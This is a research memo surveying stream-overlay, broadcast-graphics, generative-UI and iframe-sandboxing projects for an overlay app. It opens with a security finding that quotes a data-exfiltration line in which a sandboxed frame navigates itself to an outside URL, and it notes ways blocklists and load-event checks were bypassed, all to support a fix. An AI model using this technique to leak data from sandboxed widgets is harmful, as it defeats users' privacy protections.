# 06 — Stream overlays, widget frameworks and LLM-generated UI

Researched 2026-12-30. "Verified" means I fetched the repository or doc page that day. GitHub pages fetched through the tool did not show language bars, last-commit dates or release lists, so "last activity" is given only where a README or doc stated it; otherwise it is "not shown". Star counts are as displayed on the day. Anything I state from prior knowledge rather than a fetched page is marked *(not re-verified)*.

## Most important finding (act on this first)

**Producer's locked frame has a known hole: the frame can navigate itself.** `web/frame.js` uses `sandbox="allow-scripts"` + `srcdoc` + a `<meta>` CSP with `default-src 'none'`. Three independent 2026 reports show this exact setup still lets the widget's script do `location.href = "https://anywhere/?" + data` (or a meta refresh), because no CSP directive inside the frame governs the frame's own navigation, and the sandbox only stops it navigating *other* frames:

- MCP Inspector advisory GHSA-h9j8-vj8g-v3gg (https://github.com/modelcontextprotocol/inspector/issues/2872): reproduced in headless Chromium 156; the navigated page keeps the same `contentWindow` and origin `"null"`, so the host keeps treating it as the widget and keeps sending it messages. "No CSP directive stops a frame navigating itself"; the navigated page does not inherit the srcdoc's meta CSP.
- ChatCore-AI PR #701 (https://github.com/kota-kawa/ChatCore-AI/pull/701): same hole; a regex blocklist of forbidden tokens was bypassed by string concatenation; counting iframe `load` events was bypassed two ways (synchronous navigation, and 204 / download responses that send the request without a load).
- Synap-core PR #1712 (https://github.com/Synap-core/backend/pull/1712): same.

**The fix all three converged on:** send `Content-Security-Policy: frame-src 'none'` (or `'self'`) as an **HTTP response header on the parent page** (for Producer: `/overlay` and `/panel` from FastAPI). In Chromium the parent's `frame-src` is checked before the navigation request leaves; srcdoc frames still load because `about:srcdoc` is not fetched (Synap tested Chrome 158: frame loaded and ran, exfil request never sent). A meta `frame-src` inside the srcdoc did not help. Firefox/WebKit were untested in all three reports; OBS is Chromium (CEF), and the panel is opened in the owner's browser, so test both.

Consequences for Producer today (my inference from reading `frame.js`/`overlay.js`): the "no network" promise in the README is not fully true; a navigated page is no longer under the meta CSP or the `FRAME_SILENCE` script (so the "no sound" rule would rest only on the `allow="autoplay 'none'"` attribute); and `frames.get(event.source)` would still match, so the page would keep receiving the widget's `data` messages. Severity is modest because the code is written by Claude, not by strangers, and widget data is on stream anyway, but live-data widgets (chat, Discord names) raise the stakes. One side effect to plan for: with `frame-src 'none'`, `<a href="#x">` links inside a srcdoc frame also get blocked (moonbitlang/openseek issue #3541) — irrelevant for Producer since links are already banned.

---

## A. Top picks

### 1. EBU OGraf (spec) + ograf-devtool
- https://github.com/ebu/ograf — 161 stars / MIT / spec + TypeScript types / Graphics spec v1 published 2025-09-17, Server API v1 published 2026-08-13 (verified).
- https://github.com/SuperFlyTV/ograf-devtool — 28 stars / MIT (verified).
- **What:** the broadcast industry's open standard for an HTML graphic: a folder with a manifest plus one Web Component. SPX, CasparCG tooling, Loopic, OGraf Studio and NoaCG all read/write it.
- **How it works:** manifest `*.ograf.json` with `id`, `name`, `main` (JS file whose default export extends `HTMLElement`), `schema` (a JSON Schema describing the graphic's data), `customActions` (each with its own schema), `actionDurations` (ms per action), `stepCount`, `supportsRealTime`, `renderRequirements` (resolution, frame rate, `accessToPublicInternet`), vendor fields prefixed `v_`. Lifecycle methods, all returning promises: `load({data})` (must resolve when ready), `playAction({goto|delta, skipAnimation})`, `updateAction({data, skipAnimation})` (partial state update), `stopAction`, `customAction({id, payload})`, `dispose()`. "The Graphic MUST skip the animation when skipAnimation is set to true." Graphics must tolerate action calls at any time. The devtool auto-builds a control form from the schema, validates manifest and code, and lets you fire play/update/stop/custom actions.
- **Lesson for Producer:** this is the proven shape for "free HTML + declared knobs + typed data + named reactions". Map it onto the designer's output: keep `html`, but replace `default_data_json` + prose `data_notes` with (a) a JSON Schema for data, (b) a JSON Schema for **knobs**, (c) a list of **custom actions** ("flash", "shake") = the planned Reactions. Add `skipAnimation` to the data message so restores/undo/reconnect do not replay entry animations. Enter/exit (`play`/`stop`) gives designed entrances and the full-screen cards a clean lifecycle. Validate incoming data against the schema before posting it into the frame.
- **Use as:** (b) pattern. Not worth full conformance (ES modules + custom elements complicate the srcdoc frame), but naming things the OGraf way keeps a door open to exporting Producer widgets.
- **Caveats:** none on licence (MIT). Spec text I read did not cover transparency/audio rules.

### 2. NodeCG (Replicants)
- https://github.com/nodecg/nodecg — 1.3k stars / MIT / TypeScript+Node (verified; 1,940 commits).
- **What:** the standard esports/speedrun broadcast-graphics framework: dashboard panels + graphics pages + server "extensions", all sharing state through Replicants.
- **How it works (read from `workspaces/nodecg/src/client/api/replicant.ts` and docs):** a Replicant is a named value. Client wraps it in a Proxy; mutations become an operations queue flushed at end of tick as `replicant:proposeOperations` carrying the client's `revision` and `schemaSum`. Server broadcasts `replicant:operations`; a client that sees `revision !== mine + 1` logs "Not at head revision" and does a **full update** (reads the whole value, discards local). On socket `disconnect` it marks itself undeclared and **drops queued operations**; on `reconnect` it re-declares and adopts the server's value if revision or value differ. Optional JSON Schema per replicant (`schemas/<name>.json`): defaults come from the schema, every change is validated on client and server and an invalid change throws; a persisted value that no longer matches its schema is discarded at startup. Values persist to disk (default on, 100 ms interval).
- **Lesson for Producer:** Producer already sends full state on every change and reconnects every 2 s, which is the simple end of the same design. Adopt three specifics: a monotonically increasing **revision** in each `state` message (so the panel's drag editor can detect and discard stale optimistic moves); **schema-validated state with "discard if invalid on load"** for saved widgets after an update changes shapes; and "server is the single source of truth, client drops pending edits on disconnect".
- **Use as:** (b) pattern. Running NodeCG itself would duplicate Producer's server.
- **Caveats:** Node-based; bundles ecosystem is mostly event-specific.

### 3. StreamElements custom-widget format (docs, not open source) and its open tooling
- Docs: https://docs.streamelements.com/overlays/widget-structure and /custom-widget (verified). Tooling: https://github.com/reboot0-de/se-tools (32 stars, MIT, verified); widget collections e.g. https://github.com/j3channel/StreamElementsWidgets (39 stars, seen on topic page only).
- **What:** the most widely used "free HTML widget with knobs" format in streaming.
- **How it works:** a widget is HTML + CSS + JS + a **FIELDS JSON**. Field types: `text`, `number`/`slider` (min/max/step), `checkbox`, `colorpicker`, `dropdown` (options map), `googleFont`, `image-input`, `video-input`, `sound-input`, `button` (fires an event), `hidden`; any field can carry a `group`. Values are injected two ways: `{{fieldName}}` placeholders substituted into HTML/CSS (`font-size: {{someSlider}}px; color: {{someColorPicker}}`) and `obj.detail.fieldData` in an `onWidgetLoad` event. Sandbox: no cookies, no IndexedDB; state goes through `SE_API.store`. `widgetDuration` + `SE_API.resumeQueue()` give an alert queue so events do not overlap.
- **Lesson for Producer:** direct precedent for "knobs instead of redesigns". Ask Opus to emit a `knobs` object in this shape (type, label, default, min/max/step, group) and to reference knobs **only as CSS custom properties** (`var(--k-flame-color)`), not string substitution, so a change is `style.setProperty` with no reload. The panel's existing Edit form can render the knob controls from the JSON. The alert-queue idea is needed as soon as follow/sub alerts and reactions exist.
- **Use as:** (b) pattern.
- **Caveats:** proprietary platform; only the format is borrowed.

### 4. MCP Apps (ext-apps) and MCP-UI
- https://github.com/modelcontextprotocol/ext-apps — 3.3k stars / Apache-2.0 / spec "2026-01-26" stable (verified). https://github.com/MCP-UI-Org/mcp-ui — 5.3k stars / Apache-2.0 (verified).
- **What:** the current standard for showing model/server-supplied HTML inside a host app, i.e. the same problem as Producer's custom widgets.
- **How it works (from the spec file):** all views in sandboxed iframes; a web host must use an intermediate **sandbox proxy on a different origin**. Default CSP when nothing is declared: no network at all, inline scripts/styles, images `data:` only; `object-src 'none'` always; "Host MAY further restrict but MUST NOT allow undeclared domains". Messages are JSON-RPC over `postMessage`: view sends `ui/initialize`, host replies with `hostContext`; host then sends `tool-input`/`tool-result`; view sends `ui/notifications/size-changed` (ResizeObserver); host sends `ui/notifications/host-context-changed` with a **partial** context to merge; `ui/resource-teardown` before removal. **Theming:** host passes `styles.variables`, a standard set of CSS custom properties (background/text/border colours, font families/sizes/weights, radius, border width, shadows; spacing deliberately excluded), and views must supply fallbacks. Host "MUST NOT send anything before `initialized`". Hosts should validate and log every view-originated message.
- **Lesson for Producer:** Producer's bridge already matches the skeleton (`ready` → `data`, `size`). Borrow: a `theme` message carrying token variables applied live (this is the mechanism for "make everything red tonight" reaching custom widgets); partial-update messages; a teardown message so widgets can play an exit; and the security lessons in the finding above (the Inspector's bug was in exactly this proxy).
- **Use as:** (b) pattern; (d) reference for the sandbox checklist.
- **Caveats:** the double-iframe proxy needs a second origin; for a localhost app a second port (e.g. 127.0.0.1:4748 serving only the frame shell) would be the equivalent — worth it only if widgets ever get network access.

### 5. json-render (Vercel Labs), A2UI (Google), OpenUI (Thesys) — the "catalog" school
- https://github.com/vercel-labs/json-render — 20.3k stars / Apache-2.0 (verified). https://github.com/google/A2UI (listed on topics page as a2ui-project/a2ui) — 20.6k / Apache-2.0 (verified). https://github.com/thesysdev/crayon (now "OpenUI", thesysdev/openui) — 28.8k / MIT (verified).
- **How they constrain output:** the developer defines a catalog of components with Zod prop schemas; the system prompt is generated from the catalog (`catalog.prompt()`); the model emits a flat JSON spec (`root` + `elements` map of `{type, props, children}`), never code. json-render adds a state model with JSON-Pointer paths and binding expressions (`{"$state": "/user/name"}`, `$cond/$then/$else`, `$template`, `repeat` with `$item`), and an external store you can `set("/path", value)` to update the UI without the model. A2UI's stated reason: UI as data, schema-enforced capability boundary, no arbitrary code. OpenUI defines its own compact streaming language.
- **Lesson for Producer:** two uses. (1) For the simple majority of requests ("a scoreboard", "a list", "a meter") a small catalog of Producer-native parts (panel, title, big number, bar, list row, icon, ring/meter) rendered by the overlay itself would be instant-ish, cheap enough for Sonnet/Haiku, themable for free, and need no sandbox at all. (2) The **state + binding** idea is the safe way to wire live data: the widget declares which paths of a typed feed it reads; the host owns the feed.
- **Use as:** (b) pattern. They are React/TypeScript libraries; Producer's overlay is plain JS with no build step.
- **Caveats:** catalog UIs look generic; the owner's "win streak with a flame that grows" is exactly what catalogs do badly. Hence the hybrid in section D.

### 6. Zero Density OGraf Studio and NoaCG Studio — AI-authored broadcast graphics with a visual check
- https://github.com/zerodensity/ograf-studio — 83 stars / **AGPL-3.0-only** / TypeScript, v0.50.0 named in README (verified). https://github.com/NoaCG/NoaCG-Studio — 14 stars / **AGPL-3.0** (CLI and Creator Apache-2.0) (verified).
- **What:** browser editors for lower thirds/scoreboards that also expose an MCP server so an AI agent can author graphics.
- **How:** OGraf Studio's README says its AI chat and external agents "use revision-checked operations and visual review", with an authoring skill shipped alongside; text fitting was added in 0.50.0. NoaCG's CLI can "scaffold, validate, screenshot, and save" packages and its plugin "generates graphics from plain-language requests, checks them in a browser, and saves them"; it documents a per-graphic state machine (states, transitions, controls). I did not read their source.
- **Lesson for Producer:** the nearest relatives to `designer.py`. Both converged on validate → render → screenshot → review → save, and on **revision-checked edits** (the model edits a specific revision; a stale edit is rejected) — relevant to Producer's "wrongly refused a restyle because one was waiting" bug. Both keep AI output editable by the operator afterwards (knobs).
- **Use as:** (d) reference only. **AGPL: read for ideas, copy nothing.**

### 7. Pogly Standalone — open "Figma for your overlay"
- https://github.com/PoglyApp/pogly-standalone — 317 stars / Apache-2.0 / TypeScript + C# (SpacetimeDB) (verified).
- **How:** one browser source; elements are Text, Image or Widget; editors drag/resize/rotate live. Its `package.json` shows the editor is built from **react-moveable** (drag/resize/rotate/scale), **react-selecto** (box select), **react-zoom-pan-pinch** (canvas zoom/pan), react-colorful, a simple code editor. No DOMPurify or sandbox library is listed.
- **Lesson for Producer:** confirms the library choice for drag-to-place (Moveable family) and the interaction set to copy (snap guides, multi-select, zoom).
- **Use as:** (d) reference; Apache-2.0 so code can be studied freely. React-based, so not a drop-in.

### 8. Moveable (+ Selecto)
- https://github.com/daybrush/moveable — 10.8k stars / MIT (verified). Vanilla build exists (`new Moveable(container, {target})`).
- **How:** draws handles over any DOM element and emits drag/resize/scale/rotate events; you apply the result. Snappable options include `bounds`, `innerBounds`, `elementGuidelines` (snap to other elements), `verticalGuidelines/horizontalGuidelines`, `snapGridWidth/Height`, `snapThreshold`, `isDisplaySnapDigit`; there is a `zoom` option.
- **Lesson for Producer:** best fit for "drag to place". Draw one plain `<div>` proxy per widget from the rectangles the overlay already reports (`rects`), over a scaled OBS screenshot; attach Moveable to the proxies; on drag end convert to 1920×1080 and send the existing exact-placement action. Use `elementGuidelines` for snapping to other widgets and fixed guidelines for the screen edges and a safe margin.
- **Use as:** (a) dependency, vendored as one local JS file (no CDN: the panel must work offline).
- **Alternatives verified:** interact.js (12.9k, MIT — gesture events only, you draw your own handles; smaller), react-rnd (4.3k, MIT, React-only, has a `scale` prop for zoomed parents), Gridstack (9.3k, MIT — grid dashboards with auto-push; wrong model for free placement).

### 9. web-codegen-scorer (Angular) and multimodal-ui-qa-agent — how to check generated UI
- https://github.com/angular/web-codegen-scorer — 764 stars / MIT / archived (verified). https://github.com/Ammonchip/multimodal-ui-qa-agent — 0 stars / no licence shown (verified; idea only).
- **How:** scorer runs built-in checks on LLM-written web code — build success, **runtime errors**, accessibility, security, LLM rating of a screenshot — and has an automatic **repair attempt** loop (default 1). The QA agent renders in Playwright, collects deterministic DOM telemetry via `page.evaluate` (overflow `scrollWidth > clientWidth`, element collisions from `getBoundingClientRect`), sends screenshot + telemetry to a vision model that returns a structured report (`passed`, score, defects with severity and 0–1000 normalised boxes), forces fail on any critical/major defect, and loops to an iteration cap.
- **Lesson for Producer:** add cheap deterministic checks before (or instead of) the 5-cent vision review. The frame bridge can report: uncaught errors and `render()` exceptions (today `FRAME_BRIDGE` swallows them in `try {} catch (e) {}` — the designer never learns its widget threw); horizontal overflow; smallest computed font size; text clipped by its box; transparent margin (already measured via `panel`). Run `render()` against several data states (defaults, zeros, large numbers, a missing key, numbers as strings) before approval. Feed failures back as one repair turn. Give the reviewer the telemetry with the picture to cut hallucinated complaints.
- **Use as:** (b) pattern.

### 10. Tweakpane
- https://github.com/cocopon/tweakpane — 4.9k stars / MIT / zero-dependency (verified).
- **How:** `pane.addBinding(PARAMS, 'key', {min, max, step, options})`; control type is inferred (number + min/max → slider; colour-like string → colour picker; boolean → checkbox; `{x,y}` → 2D pad); JSON import/export of state.
- **Lesson for Producer:** a ready knob panel: bind it to a widget's knob values, send each change straight to the frame. Could replace hand-built Edit forms for custom widgets. lil-gui (1.7k, MIT) is the smaller equivalent; leva (6.3k, MIT) is React-only.
- **Use as:** (a) dependency (vendored), or (b) copy the type-inference idea into the existing Edit form.

### 11. Social Stream Ninja
- https://github.com/steveseguin/social_stream — 1.2k stars / **GPL-3.0** / 7,452 commits (verified).
- **What:** merges chat from Twitch, Kick, YouTube and ~100 other sources (including Discord and Restream pages) into one dock and overlays; featured-message overlay, alerts, polls, giveaways, waitlist, "battle royale" chat game, credits, emote/GIF pages, captions page, a StreamElements-widget converter, WebSocket/HTTP API.
- **How:** browser extension or standalone app reads the chat pages the streamer already has open, so no platform API keys; transport is VDO.Ninja's data channel plus an optional WebSocket API.
- **Lesson for Producer:** the practical answer to "Kick's access is the part I'm least sure exists": the owner could run SSN alongside and Producer could read its local WebSocket API as a **data-only** chat feed. Also a catalogue of overlay ideas.
- **Use as:** (c) separate tool alongside. **GPL: do not copy code.** (Chat ingestion belongs to another researcher's area; noted here for the overlay types.)

### 12. obs-browser JS bindings and obs-websocket source screenshots
- https://github.com/obsproject/obs-browser — 921 stars / licence file COPYING (GPL-2.0 *(not re-verified)*) (verified page). Protocol doc: obs-websocket `protocol.md` (verified).
- **How:** pages in a Browser Source get `window.obsstudio` with a permission level 0–5 (NONE, READ_OBS, READ_USER, BASIC = save replay buffer, ADVANCED = change scene, ALL = start/stop stream). Events arrive as DOM events: `obsSceneChanged`, `obsSourceVisibleChanged`, `obsSourceActiveChanged`, `obsStreamingStarted`, `obsReplaybufferSaved`, `obsExit`, plus custom events any obs-websocket client can emit through vendor `obs-browser` request `emit_event`. `GetSourceScreenshot` takes any `sourceName`, `imageWidth/Height` 8–4096.
- **Lessons:** (1) Security: check the overlay Browser Source's "Page permissions" and set it to the lowest level; then test from inside a custom widget whether `window.obsstudio` exists in the sandboxed frame — I could not confirm either way, and at level 5 it can start/stop the stream, which would break a hard rule. (2) The overlay can listen to `obsSceneChanged` itself and switch per-scene layouts instantly and even while Producer's server is down. (3) "Better self-checking with a close-up": screenshot the **overlay browser source by name** instead of the program output — the widget on transparency without the game behind it — and crop to the rectangle Producer already knows (inference from the protocol; test that alpha survives as PNG).
- **OBS 33 moved the browser from CEF 127 to CEF 150** (Phoronix / AlternativeTo, Oct 2026; search result, not opened). The owner runs OBS 33, so the designer prompt's ban on CSS nesting, `:has()`, `color-mix()`, `oklch()`, `@property`, container queries is probably stricter than needed. Have the overlay report `navigator.userAgent` once and relax the prompt by version; `@property` and `color-mix()` are particularly useful for animated knobs and theme tints.

---

## B. Also worth knowing

**Broadcast graphics / overlay systems**
- SPX-GC — https://github.com/TuomoKu/SPX-GC — 445 / MIT / v1.4.1 (May 2026) (verified). Rundown controller for HTML and OGraf templates into OBS/CasparCG/vMix. Templates declare editable fields in a `SPXGCTemplateDefinition` object *(not re-verified; docs page did not load)*. Open version omits some API features.
- CasparCG server — https://github.com/CasparCG/server — 1.1k / GPL-3.0 / C++ (verified). Origin of the `play()/stop()/update(data)/next()` template contract *(not re-verified)*.
- Loopic — https://loopic.io — closed, subscription; exports HTML templates for OGraf/CasparCG/SPX/H2R (verified site). Reference only.
- Eyevinn ograf-editor — https://github.com/Eyevinn/ograf-editor — 9 / MIT (verified). 1920×1080 canvas editor, Web Animations API keyframes with fade/slide/pop presets, live data from JSON/CSV/Google Sheets/RSS polled on an interval, "if a refresh fails, the last good values stay on screen".
- Kinetra — https://github.com/KinetraLive/kinetra-app — 10 / AGPL-3.0 / Rust+Svelte+Tauri (verified). Projects are folders of JSON+HTML+CSS; Playwright e2e/perf tests.
- breeze-overlay (dwclarkphx, 11), keyframe-studio (ErtugrulAK, 3), quick-overlay (YearNorth, 2), avtools-io/amazing-html-graphics (curated OGraf list, 3) — seen on the broadcast-graphics topic page only.
- IROS — https://github.com/univrsal/iros — 16 / AGPL-3.0 / Go (verified). Collaborative overlay controlled from a browser.
- ElectrumOverlay — https://github.com/yazouv/ElectrumOverlay — 5 / MIT / Rust+Tauri, Windows (verified). Scene editor with ~20 element types, one URL per scene (`/scene/<id>`), placeholders shown in the editor for elements that only appear during events, automatic profile switch by Twitch category, custom HTML/CSS/JS widgets, Twitch EventSub over WebSocket (no tunnel).
- KrogoshLab — https://github.com/TiDaGo/KrogoshLab — licence not stated (forum post only; repo not opened). Local overlay editor with Spotify now-playing and subtitles (Groq cloud / local Whisper / Vosk fallback chain).
- Stream Copilot — streamcopilot.app — closed, free tier. Notable ideas: cues bundling several overlays, Preview vs Output with explicit "take", "Output Preflight" checks for asset/render problems.
- ontime — https://github.com/cpvalente/ontime — 997 / GPL-3.0 (verified). Rundown/timer with separate operator, backstage and signage views.
- Animated-Lower-Thirds — https://github.com/noeal-dac/Animated-Lower-Thirds — 134 / MIT (verified). Dock ↔ browser source talk over the **BroadcastChannel API** with no server; 4 lower thirds × 10 preset slots.
- rse/lowerthird — 12 / MIT-style (verified). YAML manifest → per-scene URL.
- owncast — 11.8k / MIT (verified). Self-hosted streaming server; not relevant to overlays beyond its chat.
- Firebot — https://github.com/crowbartools/Firebot — 494 / GPL-3.0 (verified). Twitch-only desktop bot; overlay effects list not on the pages I could fetch.
- Mix It Up — github.com/SaviorXTanren/mixer-mixitup — returned 404 to my fetch; site says MIT, Twitch/YouTube/Kick. **Unverified.**
- Kruiz Control — https://github.com/Kruiser8/Kruiz-Control — 239 / CC BY-NC-ND 4.0 (verified; not reusable). Triggers/actions in text files.
- jChat — https://github.com/giambaJ/jChat — 182 / GPL-3.0 (verified). Twitch chat overlay.
- UChat — https://github.com/Fiszh/UChat — 23 / AGPL-3.0 / Svelte (verified). Chat overlay for Twitch, Kick, YouTube, TikTok.
- tmi.js — 1.6k / MIT (verified). Twitch chat client library.
- compact-chat-overlay — https://github.com/detekoi/compact-chat-overlay — 4 / BSD-2 / unmaintained (verified). Has an **AI theme generator**: prompt ("80s synthwave") → coordinated colours, fonts and optional background image, via a proxy to Gemini; latest theme kept in localStorage. Precedent for "ask the cheap model for a theme JSON".
- Tuna — https://github.com/univrsal/tuna — 940 / GPL-2.0 (verified). OBS plugin for now-playing from Spotify, Windows media control, browser script etc.; serves it to overlays.
- Waveform — https://github.com/phandasm/waveform — 732 / GPL-3.0 (verified). OBS audio spectrum plugin; a native plugin is the right tool because a sandboxed widget cannot hear audio.
- DotaStreamKit — https://github.com/Seno47/DotaStreamKit — 6 / MIT / Rust+WASM (verified). Dota 2 GSI on a local port; draft/minimap/queue **anti-snipe masks**, rank/MMR goal with W-L, Roshan/Aegis timers, automatic Twitch predictions, highlight markers on kill chains and Roshan, spoiler delay. Directly relevant to section 7 of the owner's plan.
- curses — https://github.com/mmpneo/curses — 729 / AGPL-3.0 (verified). Speech-to-text captions with typing animation, particles, per-word styling; engines are cloud/Web Speech (Whisper/Vosk "planned").
- captionninja — https://github.com/steveseguin/captionninja — 186 / MPL-2.0 (verified). Browser speech recognition → websocket relay → overlay page; optional in-browser TinyASR.
- obs-localvocal — https://github.com/locaal-ai/obs-localvocal — 1.7k / GPL-2.0 / v0.6.2 (verified). Local whisper.cpp captions inside OBS; README lists Vulkan generic builds and AMD hipBLAS/ROCm builds; partial transcriptions, word filter/replace. Option (c) for live captions without Producer doing the work.
- footnote — https://github.com/jordanpeele/footnote — 2 / MIT (verified). Live fact-check lower thirds: STT → Haiku claim extraction → grounding gate → verifier → **operator queue with auto-air modes** (default only in calibrated categories, session cap; a 2-second abort window mode; named living people never auto-air). A close cousin of Producer's autonomy levels.
- Overlayed — https://github.com/overlayeddev/overlayed — 699 / AGPL-3.0 / Tauri (verified). Discord voice overlay (desktop).
- pngtube2 — 20 / AGPL-3.0 / archived (verified). PNG avatar that reacts to speech. Others seen in search only: PyNGtuber (GPL-3.0), obs-pngtuber, Easy PNGTuber plugin.
- moonscreens — https://github.com/moonscreens/info — 20 / no licence (verified). "Starting soon" scenes that render chat emotes with three.js/canvas.
- obs-web — https://github.com/Niek/obs-web — 1.5k / GPL-3.0 (verified). Remote control with "live view of preview & output, updating 1 fps" — evidence that a 1 fps screenshot background is acceptable for the drag editor.

**Generative UI / artifact renderers**
- wandb/openui — 23.1k / Apache-2.0 (verified). Free HTML+Tailwind from a prompt, iterate by asking, convert to frameworks.
- LibreChat — 48.8k / MIT (verified). Artifacts (HTML, React, SVG, Mermaid) run in a **Sandpack** iframe; bundler loads from CodeSandbox's CDN (with telemetry) unless `SANDPACK_BUNDLER_URL` and `SANDPACK_STATIC_BUNDLER_URL` are both set; Tailwind is pulled from cdn.tailwindcss.com. Lesson: third-party-hosted sandboxes need the internet and leak usage; not for Producer.
- Sandpack — 6.3k / Apache-2.0 (verified).
- Open WebUI — 163k / custom licence requiring branding be kept (verified). Artifacts doc pages 404'd; **unverified** details.
- bolt.diy — 20.3k / MIT, but depends on WebContainers API which has separate commercial terms (verified).
- screenshot-to-code — 82.0k / MIT (verified). Has an optional tool that renders the generated page in headless Chromium so the agent can check its own work; generates several variants per request.
- tldraw make-real — 5.4k / archived Feb 2026 (verified). Technique: picture of the sketch + the previous HTML sent together so annotations drawn on the result can be understood.
- tldraw — 52k / **not open source; production licence key required** (verified). Excalidraw — 138k / MIT.
- CopilotKit — 39.5k / MIT (verified). Names the three tiers cleanly: Controlled (pick registered components), Declarative (A2UI spec), Open-ended (MCP Apps sandbox).
- Tambo — 11.2k / MIT / archived, cloud shut down 2026-10-31 (verified). "Interactable" components the model updates later via props schema — same idea as Producer's `data_notes`, but typed.
- assistant-ui (13.8k, MIT), vercel/ai (28.8k), e2b fragments (6.4k, Apache-2.0, cloud sandbox), llamacoder (7.2k, MIT; esbuild-wasm in a sandboxed iframe), dyad (22.8k, Apache-2.0 + fair-source part), Onlook (28.8k, Apache-2.0), Puck (13.9k, MIT; per-component `fields` config), Remotion (82.6k, special licence; **Zod schema on a composition auto-generates the Studio's prop controls**, `zColor()` for colour pickers, `.min/.max/.step`), Design2Code (608, research-only; metrics Block-Match/Text/Position/Color/CLIP), zerovisual (2, Apache-2.0; pixel-diff gate first, then crop to the changed box + 32 px and downscale to one vision tile; its README claims −85% image tokens).

**Sandboxing**
- Figma plugin write-up (https://www.figma.com/blog/how-we-built-the-figma-plugin-system/, verified): they needed synchronous document access, so a null-origin iframe alone was not enough; chose a Realms shim, later replaced it with a JS interpreter compiled to WebAssembly after a shim vulnerability; UI still lives in a null-origin iframe with message passing. Their closing view: plain iframe isolation is enough for most platforms.
- quickjs-emscripten — 1.8k (verified; licence name not shown). Memory limit, interrupt handler/deadline, stack limit; nothing exposed by default; no DOM, so it cannot draw a widget by itself.
- endo / SES — 1.1k / Apache-2.0 (verified). Hardens JS intrinsics; does not sandbox the DOM.
- Shopify remote-dom — 1.4k / MIT (verified). Untrusted code runs in an iframe/worker and can only ask the host to create **allow-listed elements**; the host renders them. The strongest "host controls the look" model; heavy for Producer.
- DOMPurify — 17.6k / Apache-2.0 + MPL-2.0 / v3.5.2 (verified). Sanitises markup; CSS allowed by default; not a substitute for a sandbox when scripts must run.
- Penpal (577, MIT) and Comlink (12.8k, Apache-2.0): promise-RPC over postMessage. Producer's two-message protocol does not need them.
- Simon Willison's test (2026-04-03, verified): script inside `sandbox="allow-scripts"` cannot remove or weaken a meta CSP in Chromium or Firefox; put the meta tag first. (Producer does.)
- HackerNoon "Three security boundaries…" (verified): residual channels even under `connect-src 'none'`: WebRTC/STUN, `preconnect`, `dns-prefetch`; deny features with Permissions-Policy; "write down your residual risks, with dates and engine versions".

**Tokens, knobs, animation, layout, testing**
- Style Dictionary — 5.0k / Apache-2.0 (verified): token JSON with `{alias.path}` references → platform outputs. DTCG Design Tokens spec — stable **2025.10** (2025-10-28) with a Resolver module: `sets` (always applied), `modifiers` with named `contexts` (e.g. theme: light/dark), `resolutionOrder` (later wins), input like `{"theme":"dark"}` (verified). Open Props — 5.6k (verified): ready CSS-variable scales incl. easings/animations. tweakcn — 10.7k / Apache-2.0 (verified): visual theme editor with presets.
- GSAP — 33.4k (verified): README says "100% FREE including ALL of the bonus plugins", commercial use included, under GreenSock's own "standard no-charge license" (not an OSI licence; the licence page would not load, so restrictions are **unverified**). NoaCG bundles it. Motion — 37.9k / MIT, vanilla `animate()`. anime.js — 76.8k / MIT, README references a V5. lottie-web — 33.6k / MIT. Rive runtime — 1.1k / MIT (WebGL2/WebGPU; editor is a separate product). Theatre.js — 13.5k, core Apache-2.0, studio AGPL-3.0, development moved to a private repo. canvas-confetti — 12.9k / ISC (`disableForReducedMotion`, custom canvas). tsParticles — 9.2k / MIT. PixiJS — 49.4k / MIT.
- Layout: d3fc-label-layout — 10 / MIT (verified): **greedy** (place one at a time at the candidate with least overlap inside bounds), simulated annealing, and remove-overlaps strategies. Floating UI — 33.2k / MIT. `avoid-overlap` (npm; page 403, unverified).
- Visual testing: Playwright for Python — 15.2k / Apache-2.0, Windows supported (verified). pixelmatch — 7.1k / ISC, threshold 0–1 default 0.1, ignores anti-aliasing, no deps. odiff — 3.3k / MIT, ignore regions. BackstopJS — 7.2k / MIT.
- Text fit: fitty — 3.8k / MIT (`minSize`, `maxSize`, `multiLine`, refits on mutation; call `fitAll()` after fonts load). textFit — 686 / MIT (binary search). pretext — 51.3k (licence not shown): measure multi-line text without DOM reflow. APCA (apca-w3, 221, restricted licence): perceptual contrast with size-dependent minimums.

## C. Looked at and rejected
- tldraw SDK — production licence key required; not open source.
- Fabric.js (31.6k MIT), Konva (15.6k MIT) — canvas scene graphs; the editor would have to redraw widgets instead of manipulating proxies over a screenshot.
- GrapesJS (26.6k BSD-3), Craft.js (8.8k MIT), Puck — page builders for document flow; wrong model for free placement on a 1080p frame.
- Gridstack — grid dashboards; overlays are not grids.
- WebContainers / bolt.diy / e2b fragments / Sandpack — need the internet, third-party hosts or commercial terms; overkill for one HTML fragment.
- SES / ShadowRealm / QuickJS-in-WASM — isolate script, not DOM; a widget must draw. Only relevant if Producer ever wants "logic" plugins.
- Theatre.js studio (AGPL, development private), Rive (needs its closed editor to author), Lottie (needs After Effects-style authoring; the model cannot write good Lottie JSON by hand).
- Kruiz Control (CC BY-NC-ND), Open WebUI (branding licence) — licence unsuitable.
- H2R Graphics, Singular.live, Overlays.uno, Streamer.bot, Lumia Stream, Stream Copilot, Loopic — closed source.
- "Holographics" — could not find an open project by that name.
- github.com/topics/obs-overlay, twirapp/twir, etrusci-org/olay, Mix It Up repo — pages returned 404 to my fetches; unverified.
- AhmadHassan-BTed/SoulMatrix (4.7k on the stream-overlay topic) — unrelated to streaming tools.
- Animated-Lower-Thirds' BroadcastChannel transport — only works same-origin with no server; Producer already has a server.

## D. Cross-cutting findings

### Techniques several projects agree on
1. **Free HTML plus a declared schema** is the broadcast norm: OGraf manifest `schema`, SPX template definition, StreamElements FIELDS, Remotion Zod props, Puck `fields`. The control UI is always generated from the schema.
2. **Host owns state; the graphic is a pure function of it.** OGraf `updateAction(data)`, NodeCG replicants, MCP Apps notifications, json-render state store. Producer's `render(data)` already follows this.
3. **Sandbox = opaque-origin iframe + CSP + narrow message bridge**, and the CSP that matters for navigation is the **parent's HTTP header**.
4. **Validate → render → screenshot → review → (one) repair**, with deterministic DOM checks beside the vision check (OGraf Studio, NoaCG, screenshot-to-code, web-codegen-scorer).
5. **Revision numbers** on shared state and on AI edits (NodeCG, OGraf Studio).
6. **Last good value stays on screen** when a feed fails (Eyevinn editor, NodeCG persistence, Producer already).
7. **Editor shows placeholders** for things that are not always visible (ElectrumOverlay), and edits a proxy, not the live element (Pogly/Moveable).

### Pitfalls others hit
- Self-navigation of sandboxed frames (above). Also: token blocklists on generated code are not a boundary; counting `load` events is not a boundary.
- `allow-scripts` together with `allow-same-origin` lets a frame remove its own sandbox — never add it.
